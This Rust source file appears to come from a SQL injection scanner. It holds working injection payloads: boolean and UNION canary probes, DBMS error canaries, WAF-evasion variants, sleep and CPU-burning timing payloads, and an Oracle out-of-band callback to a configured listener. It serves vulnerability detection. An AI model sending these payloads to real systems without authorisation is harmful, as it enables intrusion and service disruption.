//! Adaptive boolean/order oracle probes for classic parameters.

use crate::prelude::*;

impl<'a> Scanner<'a> {
    pub(crate) fn boolean_pair_adaptive(
        &mut self,
        param: &TargetParam,
        baselines: &[Fingerprint],
        label: &str,
        true_value: &str,
        false_value: &str,
        use_cluster: bool,
    ) -> Result<(Option<String>, usize, bool), String> {
        let mut true_sims = Vec::new();
        let mut false_sims = Vec::new();
        let mut true_lens = Vec::new();
        let mut false_lens = Vec::new();
        let mut rounds = 0usize;
        for _ in 0..self.cfg.repeats {
            let (_, t) = self.fetch_value(param, true_value)?;
            let (_, f) = self.fetch_value(param, false_value)?;
            true_sims.push(oracle_sim(baselines, &t, use_cluster));
            false_sims.push(oracle_sim(baselines, &f, use_cluster));
            true_lens.push(t.len);
            false_lens.push(f.len);
            rounds += 1;
            if rounds >= 2 {
                let t_min = true_sims.iter().cloned().fold(1.0_f64, f64::min);
                let f_max = false_sims.iter().cloned().fold(0.0_f64, f64::max);
                let f_min = false_sims.iter().cloned().fold(1.0_f64, f64::min);
                let t_max = true_sims.iter().cloned().fold(0.0_f64, f64::max);
                // Normal orientation (AND pairs): true~baseline, false
                // diverges. Inverted (OR pairs): false~baseline, true
                // expands/diverges. Either reproducible separation is
                // an oracle.
                if oracle_confirmed(t_min, f_max) || oracle_confirmed(f_min, t_max) {
                    break;
                }
                // Rejected: true and false behave the same twice.
                let no_signal = true_sims
                    .iter()
                    .zip(&false_sims)
                    .all(|(t, f)| (t - f).abs() < 0.08);
                if no_signal {
                    break;
                }
            }
        }
        let t_min = true_sims.iter().cloned().fold(1.0_f64, f64::min);
        let f_max = false_sims.iter().cloned().fold(0.0_f64, f64::max);
        let f_min = false_sims.iter().cloned().fold(1.0_f64, f64::min);
        let t_max = true_sims.iter().cloned().fold(0.0_f64, f64::max);
        // Large HTML pages: a disappearing result row barely moves
        // token similarity, but reproducibly shortens the body while
        // the true variant keeps baseline length.
        let baseline_len = baselines.first().map(|b| b.len).unwrap_or(0);
        let len_oracle = t_min > f_max
            && baseline_len > 500
            && true_lens.iter().all(|l| l.abs_diff(baseline_len) <= 60)
            && false_lens
                .iter()
                .all(|l| *l + 20 < baseline_len && *l + 20 < *true_lens.iter().min().unwrap_or(l));
        if oracle_confirmed(t_min, f_max) || len_oracle {
            let conf = oracle_confidence(t_min, f_max, rounds);
            Ok((Some(format!(
                "{label}: true~baseline (min sim {t_min:.2}), false diverges (max sim {f_max:.2}), {rounds} A/B rounds, confidence {conf:.2}"
            )), rounds, true))
        } else if oracle_confirmed(f_min, t_max) {
            let conf = oracle_confidence(f_min, t_max, rounds);
            Ok((Some(format!(
                "{label}: false~baseline (min sim {f_min:.2}), true diverges (max sim {t_max:.2}), {rounds} A/B rounds, confidence {conf:.2}"
            )), rounds, true))
        } else {
            Ok((None, rounds, false))
        }
    }

    pub(crate) fn scan_param(&mut self, param: &TargetParam) -> Result<Finding, String> {
        let name = param.leaf.clone();
        let value = param.value.clone();
        let mut finding = Finding {
            param: param.label(),
            ..Default::default()
        };

        // Header/cookie surface: pin the baseline header value for
        // every request of this parameter scan.
        self.surface_header = match &param.location {
            Location::Header(name) => Some((name.clone(), value.clone())),
            Location::Cookie(name) => Some((
                "Cookie".to_string(),
                cookie_header_with(&self.cfg.headers, name, &value),
            )),
            _ => None,
        };
        let requests_before = self.requests;
        // Baseline stability first: an unstable endpoint cannot produce an
        // oracle. Adaptive: two samples, a third only when borderline.
        let mut baselines = Vec::new();
        for _ in 0..2 {
            let (_, fp) = self.fetch_baseline()?;
            baselines.push(fp);
        }
        let (_, borderline) = baseline_stability(&baselines);
        if (0.70..0.95).contains(&borderline) {
            let (_, fp) = self.fetch_baseline()?;
            baselines.push(fp);
        }
        let baseline = baselines[0].clone();
        let (raw_stability, stability) = baseline_stability(&baselines);
        let _ = raw_stability;
        if stability < 0.85 {
            finding.evidence.push(format!(
                "baseline unstable (min sim {stability:.2}); oracle results would be unreliable, skipping strong claims"
            ));
            self.surface_header = None;
            return Ok(finding);
        }
        finding.evidence.push(format!(
            "baseline stable (status {}, {} bytes, cluster sim {stability:.2}, raw sim {raw_stability:.2})",
            baseline.status, baseline.len
        ));
        // Volatile baseline (timestamps/ids/rotating content): compare
        // oracles on cluster tokens. Stable baseline: raw tokens, so the
        // order oracle keeps real ids.
        let use_cluster = raw_stability < 0.85;

        // 1) Syntax-break / error differential (weak signal alone), and
        // context inference for the adaptive oracle.
        let mut quote_error = false;
        let mut dbms_hint: Option<&'static str> = None;
        let mut error_signal: Option<(i32, String)> = None;
        for probe in [format!("{value}'"), format!("{value}\"")] {
            let (r, fp) = self.fetch_value(param, &probe)?;
            if let Some(sig) = sql_error(&r.body) {
                dbms_hint = dbms_from_error(&r.body);
                let dbms = dbms_from_error(&r.body)
                    .map(|d| format!(", DBMS fingerprint: {d}"))
                    .unwrap_or_default();
                error_signal = Some((
                    25,
                    format!(
                        "error differential: probe produced SQL error signature '{sig}' (status {}){dbms}",
                        r.status
                    ),
                ));
                break;
            } else if fp.status >= 500 && baseline.status < 500 {
                error_signal = Some((
                    15,
                    format!(
                        "error differential: probe status {} vs baseline {}",
                        fp.status, baseline.status
                    ),
                ));
                break;
            }
        }
        if let Some((points, evidence)) = error_signal {
            // Junk control: a benign-but-weird value must NOT error.
            // If it does, the 500 came from generic input validation,
            // not SQL parsing, and the signal is discarded.
            let (junk, junk_fp) = self.fetch_value(param, &format!("{value}!!##"))?;
            if sql_error(&junk.body).is_some() || (junk_fp.status >= 500 && baseline.status < 500) {
                finding.evidence.push(
                    "error signal discarded: junk control also errors (generic validation, not SQL parsing)"
                        .into(),
                );
            } else {
                quote_error = true;
                finding.score += points;
                finding.evidence.push(evidence);
            }
        }
        let (context, context_conf, context_reason) = infer_context(&name, &value, quote_error);

        // 2) Adaptive oracle: probe the inferred context first, stop at
        // the first reproducible confirmation, skip the other contexts.
        let candidates =
            oracle_candidates(context, &value, &param.leaf, quote_error, self.cfg.deep);
        let mut confirmed_label: Option<&str> = None;
        let mut skipped: Vec<&str> = Vec::new();
        for (label, t, f, points) in &candidates {
            if confirmed_label.is_some() {
                skipped.push(label);
                continue;
            }
            if *label == "identifier/order-oracle" {
                let (r, fp) = self.fetch_value(param, "__sqlhound_invalid__")?;
                if fp.status != baseline.status || sql_error(&r.body).is_some() {
                    finding.score += 20;
                    finding.evidence.push(format!(
                        "dynamic identifier: invalid identifier changed response (status {} vs baseline {})",
                        fp.status, baseline.status
                    ));
                }
            }
            let (evidence, _rounds, confirmed) =
                self.boolean_pair_adaptive(param, &baselines, label, t, f, use_cluster)?;
            if confirmed {
                confirmed_label = Some(label);
                finding.proof = vec![
                    format!("# baseline\n{}", self.curl_for(param, &value)),
                    format!("# true ({label})\n{}", self.curl_for(param, t)),
                    format!("# false ({label})\n{}", self.curl_for(param, f)),
                ];
                finding.score += points;
                if let Some(ev) = evidence {
                    finding.evidence.push(ev);
                }
            }
        }
        finding.evidence.push(format!(
            "adaptive oracle: context={} (confidence {context_conf:.2}, {context_reason}){}{}",
            context.label(),
            match confirmed_label {
                Some(label) => format!(", confirmed via {label}"),
                None => ", no context confirmed".to_string(),
            },
            if skipped.is_empty() {
                String::new()
            } else {
                format!(", skipped {}", skipped.join(", "))
            },
        ));

        // 2b) Deep error-canary / UNION canary proof families.
        if self.cfg.deep && finding.score < 70 {
            if quote_error {
                if let Some(ev) = self.error_canary_probe(param, &value, dbms_hint)? {
                    finding.score += 70;
                    finding.evidence.push(ev);
                }
            }
            if finding.score < 70 {
                if let Some(ev) = self.union_canary_probe(param, &value)? {
                    finding.score += 70;
                    finding.evidence.push(ev);
                }
            }
        }

        // 3) Type confusion, only while the verdict is still open.
        if finding.score < 70 {
            let (_, fp) = self.fetch_duplicate(param)?;
            let sim = oracle_sim(&baselines, &fp, use_cluster);
            if sim <= 0.70 {
                finding.score += 10;
                finding.evidence.push(format!(
                    "type confusion surface: duplicated parameter/key diverges from baseline (sim {sim:.2}); manual review needed"
                ));
            }
        }

        // 5) ORM operator/lookup probes, opt-in only. Each validated pair
        // is worth 35, capped at 70: one dialect alone stays "possible",
        // two independent dialects make a reproducible ORM oracle.
        if self.cfg.orm_probes {
            let mut orm_score = 0;
            for pair in orm_probe_pairs(param) {
                if let Some(ev) = self.boolean_pair_probe(param, &baselines, &pair, use_cluster)? {
                    orm_score += if pair.label.starts_with("filter/") {
                        70
                    } else {
                        35
                    };
                    finding.evidence.push(ev);
                }
            }
            if orm_score > 0 {
                finding.score += orm_score.min(70);
                finding.evidence.push(
                    "orm leak: backend interprets operator/lookup filters on this field; check which fields and relations are filterable".to_string(),
                );
            }
        }

        // 6) Bounded timing, opt-in only. Interleaved AB/BA sampling to
        // cancel drift, at least 3 pairs, robust verdict (median delta,
        // full separation, MAD-based z-score).
        if self.cfg.allow_timing && finding.score < 70 {
            let samples = self.cfg.repeats.max(3);
            for (label, slow_payload, fast_payload) in timing_families(context, &value) {
                let mut slow = Vec::new();
                let mut fast = Vec::new();
                for i in 0..samples {
                    if i % 2 == 0 {
                        let (_, fp) = self.fetch_value(param, &slow_payload)?;
                        slow.push(fp.elapsed_ms);
                        let (_, fp) = self.fetch_value(param, &fast_payload)?;
                        fast.push(fp.elapsed_ms);
                    } else {
                        let (_, fp) = self.fetch_value(param, &fast_payload)?;
                        fast.push(fp.elapsed_ms);
                        let (_, fp) = self.fetch_value(param, &slow_payload)?;
                        slow.push(fp.elapsed_ms);
                    }
                }
                let s = timing_stats(&slow);
                let f = timing_stats(&fast);
                let (confirmed, delta, z) = timing_verdict(&slow, &fast);
                let stats = format!(
                    "slow median {}ms (MAD {}, range {}-{}ms, n={}), control median {}ms (MAD {}, range {}-{}ms, n={}), delta {delta}ms, robust z {z:.1}",
                    s.median, s.mad, s.min, s.max, s.n,
                    f.median, f.mad, f.min, f.max, f.n,
                );
                if confirmed {
                    // A robust timing verdict (median delta, full
                    // separation, MAD z) is a confirmed oracle on
                    // its own, same weight as a boolean pair.
                    finding.score += 70;
                    finding
                        .evidence
                        .push(format!("timing oracle [{label}]: {stats}"));
                    break;
                } else if delta >= 1000 {
                    finding.score += 15;
                    finding.evidence.push(format!(
                        "timing signal inconclusive [{label}] (delta without separation/robust z): {stats}"
                    ));
                }
            }
        }

        // OOB callback confirmation, only while verdict is open.
        if finding.score < 70 {
            if let (Some(port), Some(hits)) = (self.cfg.oob_listen, self.oob_hits.clone()) {
                let host = self
                    .cfg
                    .oob_host
                    .clone()
                    .unwrap_or_else(|| "127.0.0.1".to_string());
                let token = format!(
                    "sh{}x{}",
                    self.requests,
                    std::time::SystemTime::now()
                        .duration_since(std::time::UNIX_EPOCH)
                        .map(|d| d.as_millis() % 1_000_000)
                        .unwrap_or(0)
                );
                let url = format!("http://{host}:{port}/{token}");
                for payload in [
                    format!("{value}' AND UTL_HTTP.REQUEST('{url}') IS NOT NULL-- -"),
                    format!("{value}' AND (SELECT 1 WHERE '{url}'='{url}')-- -"),
                    format!("{value} AND UTL_HTTP.REQUEST('{url}') IS NOT NULL-- -"),
                ] {
                    let _ = self.fetch_value(param, &payload);
                }
                std::thread::sleep(Duration::from_millis(500));
                if hits.lock().unwrap().iter().any(|h| h.contains(&token)) {
                    finding.score += 70;
                    finding
                        .evidence
                        .push(format!("OOB callback received at listener (token {token})"));
                } else {
                    finding
                        .evidence
                        .push("OOB payloads sent, no callback received".into());
                }
            }
        }

        finding.score = finding.score.min(100);
        finding.evidence.push(format!(
            "requests used for this parameter: {}",
            self.requests - requests_before
        ));
        self.surface_header = None;
        Ok(finding)
    }

    fn canary_marker(&self) -> String {
        format!(
            "sh{:x}{:x}",
            self.requests,
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_millis() % 0xffffff)
                .unwrap_or(0)
        )
    }

    /// Error-canary: our marker reflected inside a DBMS error,
    /// twice, with a benign same-keyword control staying clean.
    pub(crate) fn error_canary_probe(
        &mut self,
        param: &TargetParam,
        value: &str,
        hint: Option<&'static str>,
    ) -> Result<Option<String>, String> {
        let marker = self.canary_marker();
        let mut families: Vec<(&str, String, String, &str)> = vec![
            (
                "error/canary-postgres",
                format!("{value}' AND 1=CAST('{marker}' AS int)-- -"),
                format!("{value}' AND 1=CAST('1' AS int)-- -"),
                "invalid input syntax",
            ),
            (
                "error/canary-mysql",
                format!("{value}' AND extractvalue(1,concat(0x7e,'{marker}')) IS NULL-- -"),
                format!("{value}' AND extractvalue(1,'/a')=''-- -"),
                "xpath syntax error",
            ),
            (
                "error/canary-mssql",
                format!("{value}' AND 1=CONVERT(int,'{marker}')-- -"),
                format!("{value}' AND 1=CONVERT(int,'1')-- -"),
                "conversion failed",
            ),
            (
                "error/canary-oracle",
                format!("{value}' AND (SELECT UPPER(XMLType(CHR(60)||CHR(58)||'{marker}'||CHR(62))) FROM dual) IS NOT NULL-- -"),
                format!("{value}' AND (SELECT UPPER(XMLType('<a/>')) FROM dual) IS NOT NULL-- -"),
                "ora-",
            ),
        ];
        if let Some(h) = hint {
            let key = h.to_ascii_lowercase();
            let key = key.split('/').next().unwrap_or("").to_string();
            families.sort_by_key(|f| if f.0.contains(&key) { 0 } else { 1 });
        }
        for (label, probe, control, prefix) in families {
            let (r1, _) = self.fetch_value(param, &probe)?;
            let body1 = r1.body.to_ascii_lowercase();
            if !body1.contains(&marker) || !body1.contains(prefix) {
                continue;
            }
            let (rc, _) = self.fetch_value(param, &control)?;
            if rc.body.to_ascii_lowercase().contains(&marker) {
                continue;
            }
            let (r2, _) = self.fetch_value(param, &probe)?;
            let body2 = r2.body.to_ascii_lowercase();
            if body2.contains(&marker) && body2.contains(prefix) {
                return Ok(Some(format!(
                    "{label}: marker reflected in DBMS error twice, benign control clean"
                )));
            }
        }
        Ok(None)
    }

    /// UNION canary: fabricated row with our marker, zero data dump.
    pub(crate) fn union_canary_probe(
        &mut self,
        param: &TargetParam,
        value: &str,
    ) -> Result<Option<String>, String> {
        let mut columns: Option<usize> = None;
        for n in 1..=12usize {
            let probe = format!("{value}' ORDER BY {n}-- -");
            let (r, _) = self.fetch_value(param, &probe)?;
            if r.status >= 500 || sql_error(&r.body).is_some() {
                if n > 1 {
                    columns = Some(n - 1);
                }
                break;
            }
        }
        let Some(cols) = columns else {
            return Ok(None);
        };
        let marker = self.canary_marker();
        for pos in 0..cols {
            let select: Vec<String> = (0..cols)
                .map(|i| {
                    if i == pos {
                        format!("'{marker}'")
                    } else {
                        "NULL".to_string()
                    }
                })
                .collect();
            let probe = format!("{value}' AND 1=2 UNION ALL SELECT {}-- -", select.join(","));
            let (r1, _) = self.fetch_value(param, &probe)?;
            if !r1.body.contains(&marker) {
                continue;
            }
            let (r2, _) = self.fetch_value(param, &probe)?;
            if r2.body.contains(&marker) {
                return Ok(Some(format!(
                    "union/canary: marker reflected twice, {cols} columns, position {}",
                    pos + 1
                )));
            }
        }
        Ok(None)
    }
}

/// Timing payload families per DBMS, tried in order until one
/// confirms. SQLite has no sleep: a heavy LIKE/HEX/RANDOMBLOB
/// expression is the standard substitute, kept last because it
/// burns server CPU. MSSQL uses a stacked WAITFOR DELAY.
pub(crate) fn timing_families(
    context: SqlContext,
    value: &str,
) -> Vec<(&'static str, String, String)> {
    let q = if context == SqlContext::Numeric {
        ""
    } else {
        "'"
    };
    vec![
        (
            "mysql",
            format!("{value}{q} AND SLEEP(2)-- -"),
            format!("{value}{q} AND SLEEP(0)-- -"),
        ),
        (
            "postgres",
            format!("{value}{q} AND (SELECT pg_sleep(2))-- -"),
            format!("{value}{q} AND (SELECT pg_sleep(0))-- -"),
        ),
        (
            "mssql",
            format!("{value}{q}; WAITFOR DELAY '0:0:2'-- -"),
            format!("{value}{q}; WAITFOR DELAY '0:0:0'-- -"),
        ),
        (
            "sqlite",
            format!("{value}{q} AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(200000000))))-- -"),
            format!("{value}{q} AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(1))))-- -"),
        ),
    ]
}

/// Ordered boolean/order oracle candidates for a context. The inferred
/// context goes first; the scanner stops at the first confirmation.
///
/// When the quote probe produced a SQL error but the plain string pair
/// cannot confirm, closing-context pairs follow: the value may sit
/// inside `LIKE '%...%'`, parentheses, or trailing syntax that a plain
/// `' AND '1'='1` never closes (Juice Shop search is the canonical
/// case: `((name LIKE '%q%' OR ...) AND ...)` needs `%')) AND 1=1-- `).
/// Gated on the error differential so safe surfaces pay no extra
/// requests.
pub(crate) fn oracle_candidates(
    context: SqlContext,
    value: &str,
    param_name: &str,
    quote_error: bool,
    deep: bool,
) -> Vec<(&'static str, String, String, i32)> {
    let string_pair = (
        "boolean/string",
        format!("{value}' AND '1'='1"),
        format!("{value}' AND '1'='2"),
        70,
    );
    let numeric_pair = (
        "boolean/numeric",
        format!("{value} AND 1=1"),
        format!("{value} AND 1=2"),
        70,
    );
    let order_pair = (
        "identifier/order-oracle",
        format!("(CASE WHEN 1=1 THEN {value} ELSE id END)"),
        format!("(CASE WHEN 1=2 THEN {value} ELSE id END)"),
        70,
    );
    let closing_pairs = [
        (
            "boolean/like-paren",
            format!("{value}%')) AND 1=1-- -"),
            format!("{value}%')) AND 1=2-- -"),
            70,
        ),
        (
            "boolean/like",
            format!("{value}%' AND 1=1-- -"),
            format!("{value}%' AND 1=2-- -"),
            70,
        ),
        (
            "boolean/paren",
            format!("{value}') AND 1=1-- -"),
            format!("{value}') AND 1=2-- -"),
            70,
        ),
        (
            "boolean/comment",
            format!("{value}' AND 1=1-- -"),
            format!("{value}' AND 1=2-- -"),
            70,
        ),
    ];
    // Deep families (--deep): OR pairs for non-matching baselines,
    // double-quoted contexts, conditional-error for content-blind
    // endpoints, comment-space WAF evasion, numeric closings.
    let deep_string_pairs = [
        (
            "boolean/or",
            format!("{value}' OR '1'='1"),
            format!("{value}' OR '1'='2"),
            70,
        ),
        (
            "boolean/double-quote",
            format!("{value}\" AND \"1\"=\"1"),
            format!("{value}\" AND \"1\"=\"2"),
            70,
        ),
        (
            "boolean/double-quote-paren",
            format!("{value}\") AND 1=1-- -"),
            format!("{value}\") AND 1=2-- -"),
            70,
        ),
        (
            "boolean/conditional-error",
            format!("{value}' AND (SELECT CASE WHEN 1=1 THEN 1 ELSE 1/0 END)=1-- -"),
            format!("{value}' AND (SELECT CASE WHEN 1=2 THEN 1 ELSE 1/0 END)=1-- -"),
            70,
        ),
        (
            "boolean/waf-comment",
            format!("{value}'/**/AND/**/'1'='1"),
            format!("{value}'/**/AND/**/'1'='2"),
            70,
        ),
    ];
    let deep_numeric_pairs = [
        (
            "boolean/numeric-or",
            format!("{value} OR 1=1"),
            format!("{value} OR 1=2"),
            70,
        ),
        (
            "boolean/numeric-paren",
            format!("{value}) AND 1=1-- -"),
            format!("{value}) AND 1=2-- -"),
            70,
        ),
        (
            "boolean/numeric-comment",
            format!("{value} AND 1=1-- -"),
            format!("{value} AND 1=2-- -"),
            70,
        ),
        (
            "boolean/numeric-conditional-error",
            format!("{value} AND (SELECT CASE WHEN 1=1 THEN 1 ELSE 1/0 END)=1-- -"),
            format!("{value} AND (SELECT CASE WHEN 1=2 THEN 1 ELSE 1/0 END)=1-- -"),
            70,
        ),
    ];
    // Rebalanced closings (no comment): survive filtered `--`,
    // trimmed trailing space, and trailing query structure.
    let rebalanced_pairs = [
        (
            "boolean/paren-rebalanced",
            format!("{value}') AND ('1'='1"),
            format!("{value}') AND ('1'='2"),
            70,
        ),
        (
            "boolean/like-rebalanced",
            format!("{value}%' AND '1%'='1"),
            format!("{value}%' AND '1%'='2"),
            70,
        ),
        (
            "boolean/paren2-rebalanced",
            format!("{value}')) AND (('1'='1"),
            format!("{value}')) AND (('1'='2"),
            70,
        ),
    ];
    let numeric_rebalanced = (
        "boolean/numeric-paren-rebalanced",
        format!("{value}) AND (1=1"),
        format!("{value}) AND (1=2"),
        70,
    );
    let or_pair = (
        "boolean/or",
        format!("{value}' OR '1'='1"),
        format!("{value}' OR '1'='2"),
        70,
    );
    let numeric_or_pair = (
        "boolean/numeric-or",
        format!("{value} OR 1=1"),
        format!("{value} OR 1=2"),
        70,
    );
    // Identifier direction: no assumed column name.
    let direction_pairs = [
        (
            "identifier/direction",
            format!("{value} ASC-- -"),
            format!("{value} DESC-- -"),
            70,
        ),
        (
            "identifier/backtick-direction",
            format!("{value}` ASC-- -"),
            format!("{value}` DESC-- -"),
            70,
        ),
        (
            "identifier/bracket-direction",
            format!("{value}] ASC-- -"),
            format!("{value}] DESC-- -"),
            70,
        ),
        (
            "identifier/alias-list",
            format!("{value} ASC, 1-- -"),
            format!("{value} DESC, 1-- -"),
            70,
        ),
        (
            "identifier/dq-direction",
            format!("{value}\" ASC-- -"),
            format!("{value}\" DESC-- -"),
            70,
        ),
    ];
    let limit_pair = (
        "boolean/limit-case",
        format!("(CASE WHEN 1=1 THEN {value} ELSE 1 END)"),
        format!("(CASE WHEN 1=2 THEN {value} ELSE 1 END)"),
        70,
    );
    let is_limit_param = ["limit", "per_page", "page_size", "top", "offset"]
        .contains(&param_name.to_ascii_lowercase().as_str())
        && value.parse::<i64>().map(|n| n >= 2).unwrap_or(false);
    match context {
        SqlContext::Str => {
            let mut v = vec![string_pair, numeric_pair];
            if quote_error {
                v.extend(rebalanced_pairs);
                v.extend(closing_pairs);
                // OR promotion: non-matching baselines give AND pairs
                // no signal; quote_error proves SQL parsing.
                v.push(or_pair);
            } else {
                // Suppressed-error apps: one probable closing pair.
                v.push(rebalanced_pairs[0].clone());
            }
            if deep {
                v.extend(
                    deep_string_pairs
                        .into_iter()
                        .filter(|c| c.0 != "boolean/or" || !quote_error),
                );
            }
            v
        }
        SqlContext::Numeric => {
            let mut v = vec![numeric_pair, string_pair, numeric_rebalanced];
            if quote_error {
                v.push(numeric_or_pair);
            }
            if is_limit_param {
                v.push(limit_pair);
            }
            if deep {
                v.extend(
                    deep_numeric_pairs
                        .into_iter()
                        .filter(|c| c.0 != "boolean/numeric-or" || !quote_error),
                );
            }
            v
        }
        SqlContext::Identifier => {
            let mut v: Vec<_> = direction_pairs.into_iter().collect();
            v.push(order_pair);
            v.push(string_pair);
            v.push(numeric_pair);
            if deep {
                v.extend(deep_string_pairs);
            }
            v
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn closing_pairs_only_after_quote_error() {
        let plain: Vec<_> = oracle_candidates(SqlContext::Str, "apple", "q", false, false)
            .iter()
            .map(|c| c.0)
            .collect();
        assert_eq!(
            plain,
            [
                "boolean/string",
                "boolean/numeric",
                "boolean/paren-rebalanced"
            ]
        );

        let closing = oracle_candidates(SqlContext::Str, "apple", "q", true, false);
        let labels: Vec<_> = closing.iter().map(|c| c.0).collect();
        assert_eq!(
            labels,
            [
                "boolean/string",
                "boolean/numeric",
                "boolean/paren-rebalanced",
                "boolean/like-rebalanced",
                "boolean/paren2-rebalanced",
                "boolean/like-paren",
                "boolean/like",
                "boolean/paren",
                "boolean/comment",
                "boolean/or",
            ]
        );
        // Juice Shop search shape: LIKE '%q%' inside double parentheses.
        assert_eq!(closing[5].1, "apple%')) AND 1=1-- -");
        assert_eq!(closing[5].2, "apple%')) AND 1=2-- -");
    }

    #[test]
    fn deep_pairs_only_with_deep_flag() {
        let labels: Vec<_> = oracle_candidates(SqlContext::Str, "apple", "q", false, true)
            .iter()
            .map(|c| c.0)
            .collect();
        assert_eq!(
            labels,
            [
                "boolean/string",
                "boolean/numeric",
                "boolean/paren-rebalanced",
                "boolean/or",
                "boolean/double-quote",
                "boolean/double-quote-paren",
                "boolean/conditional-error",
                "boolean/waf-comment",
            ]
        );
        let numeric: Vec<_> = oracle_candidates(SqlContext::Numeric, "1", "id", false, true)
            .iter()
            .map(|c| c.0)
            .collect();
        assert!(numeric.contains(&"boolean/numeric-paren"));
        assert!(numeric.contains(&"boolean/numeric-or"));
    }

    #[test]
    fn timing_families_cover_dbms_in_order() {
        let fams = timing_families(SqlContext::Str, "apple");
        let labels: Vec<_> = fams.iter().map(|f| f.0).collect();
        assert_eq!(labels, ["mysql", "postgres", "mssql", "sqlite"]);
        assert!(fams[1].1.contains("pg_sleep(2)"));
        assert!(fams[2].1.contains("WAITFOR DELAY '0:0:2'"));
        assert!(fams[3].1.contains("RANDOMBLOB(200000000)"));
        // Numeric context: no quote break-out.
        let numeric = timing_families(SqlContext::Numeric, "1");
        assert_eq!(numeric[0].1, "1 AND SLEEP(2)-- -");
    }
}
